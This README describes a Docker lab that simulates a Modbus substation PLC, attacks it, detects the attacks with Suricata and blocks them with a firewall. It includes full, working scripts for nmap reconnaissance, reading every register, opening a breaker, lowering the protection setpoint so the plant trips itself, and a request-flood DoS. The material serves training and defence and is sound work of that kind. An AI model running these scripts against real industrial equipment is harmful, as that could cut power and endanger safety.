# Modbus/OT Attack & Detection Lab

A small electrical substation simulated in Docker. It shows three things:

1. **Attack.** An attacker on the network can read the plant and shut it down. Modbus TCP has no login and no encryption.
2. **Detect.** 10 Suricata rules caught **all 6 attacks**. In 2 minutes of normal operator traffic (**240 legitimate Modbus requests**) they raised **0 false alarms**.
3. **Protect.** An allow-list firewall blocks every host except the operator screen (HMI). The HMI keeps working.

And you can run the whole **attack → detect → tune** loop from a **browser control panel** — launch attacks, watch the plant and the IDS react, and edit the detection rules live, no terminal needed.

> ⚠️ **Lab only.** Everything runs in Docker on one machine. All values are simulated. Never point these scripts at real equipment.

![Dashboard during the attack](docs/img/2_under_attack.png)
*The plant during the attack. One Modbus write lowered the protection setpoint from 85 °C to 20 °C. The PLC's own safety logic then opened every breaker. Suricata flagged the attacker (172.30.0.66) on 9 different rules.*

---

## Drive the lab from your browser

The HMI isn't only a dashboard — it's a three-page control panel served at `http://localhost:8080`, so the whole workflow happens in the browser:

| Page | URL | What you do |
|---|---|---|
| **Dashboard** | `/` | Watch the live plant: an attack-status banner, value cards with trend sparklines, a **single-line diagram** of the feeders that turns red when a breaker trips, current/temperature charts, the PLC event log, the hosts talking to the PLC, an "alerts by rule" chart, and an alert feed with **severity + MITRE ATT&CK for ICS** technique. |
| **Attacker** | `/attacker` | Launch any of the six attacks — or the full chain — with one click and watch the **real script output stream back live**. The scripts run in the attacker container, so they come from `172.30.0.66`, exactly like the command line. |
| **Detection rules** | `/rules` | Edit `sensor/rules/local.rules` in the browser and hit **Save & reload**: the file is written and Suricata **live-reloads** its ruleset (SIGUSR2), so you can change a rule and re-test it in seconds. A parsed list shows each rule with its severity. |

![Attacker page](docs/img/4_attacker_page.png)
*Attacker page: launching the recon step; the real nmap output streams back live while the Dashboard and IDS react in another tab.*

![Detection rules page](docs/img/5_rules_page.png)
*Detection rules page: edit the Suricata rules on the left, see them parsed with severities on the right, save and live-reload with one click.*

The control panel reaches the attacker and sensor containers through the **Docker socket** (mounted into the HMI in `docker-compose.yml`). Only the six predefined scripts can be launched — the UI never runs arbitrary commands. Lab use only.

<details>
<summary><b>Reading the Dashboard — every panel, and what to watch under attack</b></summary>

The whole page refreshes once a second from a single `/api/state` call.

| Panel | What it shows | What to watch under attack |
|---|---|---|
| **Status banner** (top) | One line of truth for the plant, plus four counters: *IDS alerts*, *unauthorized hosts*, *breakers closed*, *last alert*. | Flips through four states: 🟢 **All systems normal** → 🔴 **Attack in progress** (an alert in the last 30 s) → 🟠 **Plant in abnormal state** (a breaker open or the setpoint changed) → **Incident under review** (restored, but alerts on record). |
| **Bus voltage / Frequency / Transformer temp / Trip setpoint** | Four KPI cards with a live value and a trend sparkline. | The **Trip setpoint** card turns **red** the instant it leaves 85 °C (attack 4). **Transformer temp** turns red if it ever sits at/above the setpoint. |
| **Single-line diagram** | A one-line schematic: incoming supply → main bus → the three feeder breakers. | A breaker drops to **red / OPEN** the moment it trips (attack 3 opens one; attack 4 opens all three). |
| **Feeder current** | The three feeder currents over time; a stepped red line on the right axis = number of breakers closed. | Currents collapse to 0 and the "breakers closed" line steps down when feeders trip. |
| **Temperature vs trip setpoint** | Transformer temperature against the (dashed) setpoint line. | The dashed setpoint line **drops from 85 to 20** under attack 4, crossing the temperature line — the exact condition that trips the plant. |
| **PLC event log** | The controller's own events (setpoint changes, breaker changes, protection trips). | Shows `TEMP … ≥ SETPOINT … → PROTECTION TRIP` in red — the PLC narrating its own sabotage. |
| **Hosts talking to the PLC** | Every source IP the IDS has seen on port 502, each tagged **allowed** (the HMI, `172.30.0.20`) or **UNAUTHORIZED**. | `172.30.0.66` appears as a red UNAUTHORIZED host as soon as the attacker touches the PLC. |
| **Alerts by rule** | A bar per firing rule, bar colour = severity. | Bars appear/grow as each attack fires its rules; the CRITICAL setpoint rule shows in red. |
| **Alert feed** | The latest alerts: time, **severity** badge, source, rule, **MITRE ATT&CK for ICS** technique, and SID. | The live record of the intrusion — read top-down to replay exactly what the attacker did and when. |

**Severity colours** (alert feed and the "alerts by rule" bars): 🔴 `CRITICAL` · 🟠 `HIGH` · 🟡 `MEDIUM` · 🔵 `LOW`.
</details>

---

## Why this matters

Industrial controllers (PLCs) in power, water and factories often speak **Modbus TCP**, a protocol from 1979. It has **no authentication**. Any device that can reach port 502 can read every value or send commands. In this lab the most damaging attack doesn't even touch a breaker directly. It changes one *setting*, and the PLC's own protection logic trips the whole substation.

## Architecture

```
                 ot_net 172.30.0.0/24 (Docker bridge)
 ┌──────────────────────┐ reads  ┌───────────────────────────────┐
 │ hmi  172.30.0.20     ├───────►│ plc  172.30.0.10 :502         │
 │ control panel + poll │        │ simulated substation          │
 │ http://localhost:8080│        │ (pymodbus server)             │
 └───────┬──────────────┘        │  └─ sensor: Suricata 8, shares│
         │ Docker API            │     the PLC's network, sees   │
         │ (launch attacks,      │     every packet to the PLC   │
         │  reload rules)        └───────────────────────────────┘
         ▼                                ▲
 ┌──────────────────────┐ attacks         │
 │ attacker 172.30.0.66 ├─────────────────┘
 │ nmap, pymodbus,      │
 │ tcpdump              │
 └──────────────────────┘
```

| Component | What it is |
|---|---|
| `plc/plc.py` | Simulated substation PLC: bus voltage, frequency, transformer temperature, 3 feeder breakers, and an over-temperature **trip setpoint** (85 °C). If the temperature ≥ setpoint, it opens all breakers. Every change goes to an event log. |
| `hmi/` | The control panel (Flask + Chart.js): `app.py` plus `templates/` (dashboard, attacker, rules, shared nav) and `static/app.css`. It polls the PLC read-only every second — it is the **only** host allowed to talk to the PLC — serves the live dashboard, and exposes the Attacker and Detection-rules pages, which drive the attacker and sensor containers over the Docker API. Fluid, full-width layout; works on desktop and mobile. |
| `attacker/scripts/` | 6 attack scripts and `run_all.sh`, which runs them in order and saves one `.pcap` per attack. The Attacker page launches these same scripts. |
| `sensor/rules/local.rules` | 10 Suricata detection rules. The Detection-rules page edits this file and live-reloads Suricata. |
| `tools/report.py` | Matches every alert to the attack that caused it and counts false positives in the baseline. |
| `tools/harden.sh` | Mitigation: allow-list firewall on the PLC. |
| `run_experiment.sh` | The whole experiment, repeatable: fresh lab → 2-min baseline → all attacks → report. |

### PLC register map (simulated)

| Type | Address | Meaning |
|---|---|---|
| Holding register | 0 | Bus voltage (V) |
| Holding register | 1 | Frequency (Hz × 100) |
| Holding register | 2 | Transformer temperature (°C) |
| Holding register | 3-5 | Feeder 1-3 current (A) |
| Holding register | **10** | **Over-temperature trip setpoint (°C), normally 85** |
| Coil | 0-2 | Breaker 1-3 (1 = closed) |

---

## Normal operation (baseline)

![Normal operation](docs/img/1_normal.png)

For 2 minutes the HMI was the only client. Suricata logged **240 Modbus transactions** from 172.30.0.20 and raised **0 alerts**.

## The attacks (playbook)

Six attacks run in the order a real intrusion would follow: **find → read → control → sabotage → disrupt → cover up.** Each one is a script in `attacker/scripts/`, and each has a one-click button on the **Attacker** page.

**Criticality scale** — the process-impact of each attack, highest first:

| | Level | Meaning |
|---|---|---|
| 🔴 | **Critical** | Physical/safety impact or full loss of the process. |
| 🟠 | **High** | Unauthorized control, or loss of availability/visibility. |
| 🟡 | **Medium** | Information disclosure, or unauthorized writes with limited/recoverable impact. |
| 🟢 | **Low** | Reconnaissance — no state change, but the precursor to everything above. |

| # | Attack | What it achieves | Criticality |
|---|---|---|---|
| 1 | **Recon & fingerprint** | Locates the PLC and identifies the software — the map for every later step. | 🟢 Low |
| 2 | **Read all registers** | Steals the full process state (voltages, currents, setpoint, breakers). | 🟡 Medium |
| 3 | **Open breaker 2** | Unauthorized control: cuts power to one feeder. | 🟠 High |
| 4 | **Lower the trip setpoint** | Sabotage: turns the PLC's own safety logic into a kill switch — trips the whole substation. | 🔴 **Critical** |
| 5 | **Request flood (DoS)** | Denies availability: the HMI loses visibility of the plant. | 🟠 High |
| 6 | **Restore** | Covers tracks: returns the plant to normal so the intrusion is less obvious. | 🟡 Medium |

> [!TIP]
> **Two ways to run each attack.** Click its button on the **Attacker** page (`/attacker`) and watch the output stream live, **or** run it in a terminal from the project folder. The terminal commands below are what the buttons run under the hood — both come from the attacker host `172.30.0.66`.

Every Python attack shares one helper — `common.py` — so each script is just the one Modbus call that matters. It reads the PLC address from the `PLC_HOST` env var (default `172.30.0.10`) and opens a plain Modbus/TCP socket; note there is **no login step**, because the protocol has none.

```python
# attacker/scripts/common.py
import os
from pymodbus.client import ModbusTcpClient

PLC  = os.getenv("PLC_HOST", "172.30.0.10")
PORT = int(os.getenv("PLC_PORT", "502"))

def connect() -> ModbusTcpClient:
    c = ModbusTcpClient(PLC, port=PORT, timeout=3)
    if not c.connect():
        raise SystemExit(f"cannot reach PLC at {PLC}:{PORT}")
    return c
```

<details>
<summary><b>1 · Recon &amp; fingerprint</b> &nbsp;—&nbsp; 🟢 Low &nbsp;·&nbsp; MITRE <code>T0846</code>, <code>T0888</code></summary>

**What it does.** Three `nmap` sweeps: find any host with `502/tcp` open on the subnet, scan the PLC's top 100 ports, then run the `modbus-discover` NSE script (Modbus function codes **17/43**) to ask the device what it is.

**What it achieves.** Confirms the PLC is reachable on Modbus and leaks its identity — the real run returned `Slave ID data: Pymodbus`. No process change, but this is the reconnaissance every later attack depends on.

**Why Low.** Read-only discovery; nothing on the plant changes. It is a precursor, so the IDS still flags it loudly.

```bash
# Attacker page: click "Launch · Recon & fingerprint"
docker compose exec attacker sh scripts/1_recon.sh
```

<b>The code that runs</b> — `attacker/scripts/1_recon.sh`:

```sh
nmap -sS -p 502 --open 172.30.0.0/24                              # who speaks Modbus?
nmap -sS --top-ports 100 172.30.0.10                             # what else is open on the PLC?
nmap -sS -sV -p 502 --script modbus-discover 172.30.0.10         # ask the device who it is (FC 17/43)
```

**Should trigger:** port scan (`1000008`), connection from unknown host (`1000007`), device fingerprinting FC 17 & FC 43 (`1000005`/`1000006`), read from non-HMI host (`1000004`).
</details>

<details>
<summary><b>2 · Read all registers</b> &nbsp;—&nbsp; 🟡 Medium &nbsp;·&nbsp; MITRE <code>T0801</code></summary>

**What it does.** Opens a Modbus connection and reads holding registers 0–10 (**FC 3**) and the three breaker coils (**FC 1**).

**What it achieves.** Full theft of the live process state — bus voltage, frequency, transformer temperature, feeder currents, the trip setpoint and every breaker position. **No authentication is required**; the read just succeeds.

**Why Medium.** Information disclosure only — no value is changed — but it hands the attacker everything needed to plan sabotage.

```bash
# Attacker page: click "Launch · Read all registers"
docker compose exec attacker python scripts/2_read_all.py
```

<b>The code that runs</b> — `attacker/scripts/2_read_all.py`:

```python
from common import connect

c  = connect()
hr = c.read_holding_registers(0, count=11, slave=1).registers   # FC 3: all 11 registers
co = c.read_coils(0, count=3, slave=1).bits[:3]                  # FC 1: the 3 breaker coils
print(f"voltage={hr[0]} V  frequency={hr[1]/100} Hz  temperature={hr[2]} C")
print(f"feeder currents={hr[3:6]} A  trip setpoint={hr[10]} C")
print("breakers:", ["CLOSED" if b else "OPEN" for b in co])
```

**Should trigger:** read from non-HMI host (`1000004`).
</details>

<details>
<summary><b>3 · Open breaker 2</b> &nbsp;—&nbsp; 🟠 High &nbsp;·&nbsp; MITRE <code>T0855</code></summary>

**What it does.** Writes coil 1 = `OFF` with **FC 5 (Write Single Coil)**.

**What it achieves.** Directly de-energises feeder 2 — the single-line diagram turns that feeder red and the HMI shows `B2 OPEN · 0 A`. A real, unauthorized control action on the process.

**Why High.** Causes a genuine (if localized) outage with a single packet, and no credential was needed.

```bash
# Attacker page: click "Launch · Open breaker 2"
docker compose exec attacker python scripts/3_open_breaker.py
```

<b>The code that runs</b> — `attacker/scripts/3_open_breaker.py`:

```python
from common import connect

c = connect()
print(c.write_coil(1, False, slave=1))   # FC 5: coil 1 (breaker 2) -> OFF
```

**Should trigger:** Modbus write from unauthorized host (`1000001`), breaker/coil-write command (`1000003`).
</details>

<details>
<summary><b>4 · Lower the trip setpoint</b> &nbsp;—&nbsp; 🔴 <b>Critical</b> &nbsp;·&nbsp; MITRE <code>T0836</code></summary>

**What it does.** Writes holding register 10 (the over-temperature **trip setpoint**) from `85` down to `20 °C` with **FC 6 (Write Single Register)**.

**What it achieves.** The attacker never touches a breaker. The PLC's own protection logic sees `temperature (≈54 °C) ≥ setpoint (20 °C)`, decides the transformer is overheating, and **opens every breaker** — the whole substation goes dark from one write. This is the signature ICS attack: *turn the plant's safety system against itself.*

**Why Critical.** Safety-parameter sabotage with full loss of process, triggered by changing a single value. This is why one rule (`1000010`) checks the setpoint's *value*, not just who wrote it.

```bash
# Attacker page: click "Launch · Lower the trip setpoint"
docker compose exec attacker python scripts/4_lower_setpoint.py
```

<b>The code that runs</b> — `attacker/scripts/4_lower_setpoint.py`:

```python
from common import connect

c = connect()
print("before:", c.read_holding_registers(10, count=1, slave=1).registers[0], "C")
print(c.write_register(10, 20, slave=1))   # FC 6: trip setpoint 85 -> 20 C
# the PLC now sees temp (~54 C) >= setpoint (20 C) and trips every breaker itself
```

**Should trigger:** write from unauthorized host (`1000001`), write to protection setpoint (`1000002`), and **CRITICAL setpoint below operating temperature (`1000010`)**.
</details>

<details>
<summary><b>5 · Request flood (DoS)</b> &nbsp;—&nbsp; 🟠 High &nbsp;·&nbsp; MITRE <code>T0814</code></summary>

**What it does.** Opens **8 connections** and hammers the PLC with 100-register reads for **10 seconds** (tens of thousands of requests — the final run sent 37,257, ≈3,700/s).

**What it achieves.** Saturates the controller so legitimate HMI polls are delayed or dropped — the operator loses live visibility of the plant.

**Why High.** Availability loss: in OT, "the operator can't see the process" is itself a dangerous condition, even without changing a value.

```bash
# Attacker page: click "Launch · Request flood (DoS)"
docker compose exec attacker python scripts/5_flood.py
```

<b>The code that runs</b> — `attacker/scripts/5_flood.py`:

```python
import threading, time
from common import connect

SECONDS, THREADS = 10, 8
sent = [0] * THREADS

def worker(i):
    c = connect()
    end = time.time() + SECONDS
    while time.time() < end:
        c.read_holding_registers(0, count=100, slave=1)   # 100-register read, as fast as possible
        sent[i] += 1

ts = [threading.Thread(target=worker, args=(i,)) for i in range(THREADS)]  # 8 parallel sockets
[t.start() for t in ts]; [t.join() for t in ts]
print(f"sent {sum(sent)} requests in {SECONDS}s ({sum(sent)//SECONDS}/s)")
```

**Should trigger:** Modbus request flood (`1000009`, rate threshold).
</details>

<details>
<summary><b>6 · Restore</b> &nbsp;—&nbsp; 🟡 Medium &nbsp;·&nbsp; MITRE <code>T0836</code>, <code>T0855</code></summary>

**What it does.** Writes the setpoint back to `85` (**FC 6**) and recloses all three breakers (**FC 15, Write Multiple Coils**).

**What it achieves.** Returns the plant to normal. In an intrusion this is how an attacker **covers their tracks** so the sabotage looks like a transient fault.

**Why Medium.** The plant ends up healthy, but these are still unauthorized writes — and the lab's point is that *they alert anyway*, so the clean-up is on record.

```bash
# Attacker page: click "Launch · Restore to normal"
docker compose exec attacker python scripts/6_restore.py
```

<b>The code that runs</b> — `attacker/scripts/6_restore.py`:

```python
from common import connect

c = connect()
print(c.write_register(10, 85, slave=1))              # FC 6:  setpoint back to 85 C
print(c.write_coils(0, [True, True, True], slave=1))  # FC 15: reclose all 3 breakers
```

**Should trigger:** write from unauthorized host (`1000001` ×2), write to protection setpoint (`1000002`), breaker/coil-write command (`1000003`).
</details>

<details>
<summary><b>Run the whole chain, or drive it by hand</b></summary>

```bash
# All six in order, with a pcap per attack (also the Attacker page "Run the full chain" button)
docker compose exec attacker sh scripts/run_all.sh

# Or open a shell in the attacker and run scripts yourself
docker compose exec attacker sh
cd scripts && python 4_lower_setpoint.py
```
On Windows these `docker compose` commands work in PowerShell or Git Bash. The scripts read the PLC address from `PLC_HOST` (default `172.30.0.10`).
</details>

Packet evidence for attack 4, from `captures/4_lower_setpoint.pcap` (tshark):
```
frame  src           dst           func  register  value
4      172.30.0.66   172.30.0.10   3     10                 <- read the current setpoint
8      172.30.0.66   172.30.0.10   6     10        20       <- Write Single Register: setpoint = 20 °C
```
There is no authentication step anywhere in the exchange: connect, write, done.

## Detection results

These come from `tools/report.py` on the final run; see [docs/results.md](docs/results.md):

| Attack | Detected | Alerts (rule: count) |
|---|---|---|
| 1 Recon | ✅ | port scan: 5 · connection from unknown host: 3 · fingerprinting FC 17: 1 · fingerprinting FC 43: 1 · read from non-HMI host: 1 |
| 2 Read everything | ✅ | read from non-HMI host: 1 |
| 3 Open breaker | ✅ | write from unauthorized host: 1 · breaker command (coil write): 1 |
| 4 Lower setpoint | ✅ | write from unauthorized host: 1 · write to trip setpoint: 1 · connection from unknown host: 1 · **CRITICAL setpoint below operating temperature: 1** |
| 5 Flood | ✅ | request flood: 2 |
| 6 Restore | ✅ | write from unauthorized host: 2 · write to trip setpoint: 1 · breaker command: 1 |
| **Baseline (normal HMI traffic, 2 min)** | — | **0 alerts / 240 transactions** |

![After all attacks](docs/img/3_after_all_attacks.png)
*After the restore step: the plant is back to normal, and the IDS keeps the full history of 24 alerts, all from 172.30.0.66.*

### The rules ([sensor/rules/local.rules](sensor/rules/local.rules))

| SID | Rule | Idea | MITRE ATT&CK for ICS |
|---|---|---|---|
| 1000001 | Modbus WRITE from unauthorized host | Any write function code from a host that is not the HMI | T0855 Unauthorized Command Message |
| 1000002 | Write to protection trip setpoint | This setting should never change remotely, so alert on any source | T0836 Modify Parameter |
| 1000010 | CRITICAL: setpoint set below operating temperature | Value check: setpoint < 60 °C means a forced trip | T0836 Modify Parameter |
| 1000003 | Breaker command (coil write) | Coil writes from a host that is not the HMI | T0855 Unauthorized Command Message |
| 1000004 | READ from non-HMI host | Data collection / recon (rate-limited to 1 per minute per source) | T0801 Monitor Process State |
| 1000005/6 | Device fingerprinting (FC 17 / FC 43) | Function codes that scanners use | T0888 Remote System Information Discovery |
| 1000007 | Connection to 502 from unknown host | New TCP sessions to the PLC | T0846 Remote System Discovery |
| 1000008 | Port scan against the PLC | ≥ 20 SYNs in 10 s | T0846 Remote System Discovery |
| 1000009 | Request flood | ≥ 100 requests in 5 s from one source (the HMI sends about 2/s) | T0814 Denial of Service |

### Something I learned: Suricata counts Modbus addresses from 1

My first setpoint rule used `address 10`, and it **never fired**, even though Suricata's own log showed the write to address 10. So I replayed `4_lower_setpoint.pcap` offline against test rules for addresses 9, 10 and 11. **Only `address 11` matched.** Suricata's `modbus: address` uses the 1-based *register number*, while the protocol (and pymodbus, and Wireshark's "Reference Number") use the 0-based address. The rule now uses `address 11`, with a comment explaining why. Without testing every rule against real attack traffic, this gap would have gone unnoticed.

## Protection: allow-list firewall

Detection only tells you that something happened. In OT the first defence is to make sure only the HMI can reach the PLC. `tools/harden.sh` adds two iptables rules to the PLC's interface ([full output](docs/hardening_output.txt)):

```
$ sh tools/harden.sh
 pkts bytes target  prot  source        destination
    0     0 ACCEPT  tcp   172.30.0.20   0.0.0.0/0     tcp dpt:502
    0     0 DROP    tcp   0.0.0.0/0     0.0.0.0/0     tcp dpt:502

$ docker compose exec attacker python scripts/2_read_all.py
Connection to (172.30.0.10, 502) failed: timed out

$ docker compose logs hmi   # the HMI keeps working
HMI V=232 f=50.08 T=56 I=[80, 86, 117] trip@85 breakers=[True, True, True]
```

Other mitigations a real site would add:
- Network segmentation (IEC 62443 zones and conduits) with the PLC on its own VLAN.
- A Modbus-aware gateway that only allows read function codes from monitoring systems.
- Modbus/TCP Security (TLS with role-based certificates) where the devices support it.
- Write protection on the PLC itself (key switch or run mode).
- Sending these IDS alerts to a SIEM.

## Limitations (being honest)

- The PLC is a Python simulation (pymodbus), not real hardware. Timing and responses differ from a real PLC.
- Suricata raised `value_mismatch` **anomaly** events (277 in the final run) on the simulator's normal responses. It is a protocol-parser quirk of pymodbus, not an alert; none of my rules match on it. With a real PLC I would check this before building any rule on parser anomalies.
- The rules trust the HMI's IP address. An attacker who takes over the HMI, or spoofs its IP on a flat network, would not trigger the "unauthorized host" rules. The setpoint rules (1000002/1000010) still fire, because they don't depend on the source.
- One run, one machine, one attacker. The numbers show the rules work. They are not a benchmark.

## Run it yourself

Requirements: Docker Desktop (or Docker + Compose). On Windows, run the `.sh` commands in **Git Bash** with `export MSYS_NO_PATHCONV=1` first.
```bash
docker compose up -d --build        # start the lab, open http://localhost:8080
sh run_experiment.sh                # full experiment: baseline + all attacks + report (~6 min)
sh tools/harden.sh                  # apply the firewall (sh tools/harden.sh undo to remove)
docker compose down
```
Then open **http://localhost:8080** and use the three pages — Dashboard, Attacker, Detection rules — described in [Drive the lab from your browser](#drive-the-lab-from-your-browser) above; you can run every attack and reload rules from there without the command line. Packet captures go to `captures/` (open them in Wireshark); Suricata logs go to `sensor/logs/` (`fast.log`, `eve.json`).

## What this project shows

- **OT/ICS security basics:** Modbus TCP, function codes, why there is no authentication, and how process safety logic can be turned against the plant.
- **Offensive:** recon with nmap NSE, unauthorized reads and writes, and DoS with Python/pymodbus.
- **Defensive:** writing and testing Suricata 8 rules (Modbus keywords, thresholds), measuring false positives against a baseline, and finding and fixing a rule bug by replaying pcaps.
- **Engineering:** Docker Compose networking, a Flask + Chart.js control panel (dashboard, attack launcher, live rule editor driven through the Docker API), and a repeatable experiment script with an automatic results report.

## Structure
```
plc/            simulated substation PLC
hmi/            control panel: dashboard + attacker + rules pages (Flask, Chart.js)
                app.py, templates/ (index, attacker, rules, _nav), static/app.css
attacker/       attack scripts (nmap, pymodbus, tcpdump)
sensor/         Suricata config + rules, logs
tools/          report.py (results), harden.sh (firewall)
captures/       pcap per attack + timeline
docs/           screenshots, results.md, hardening output
```
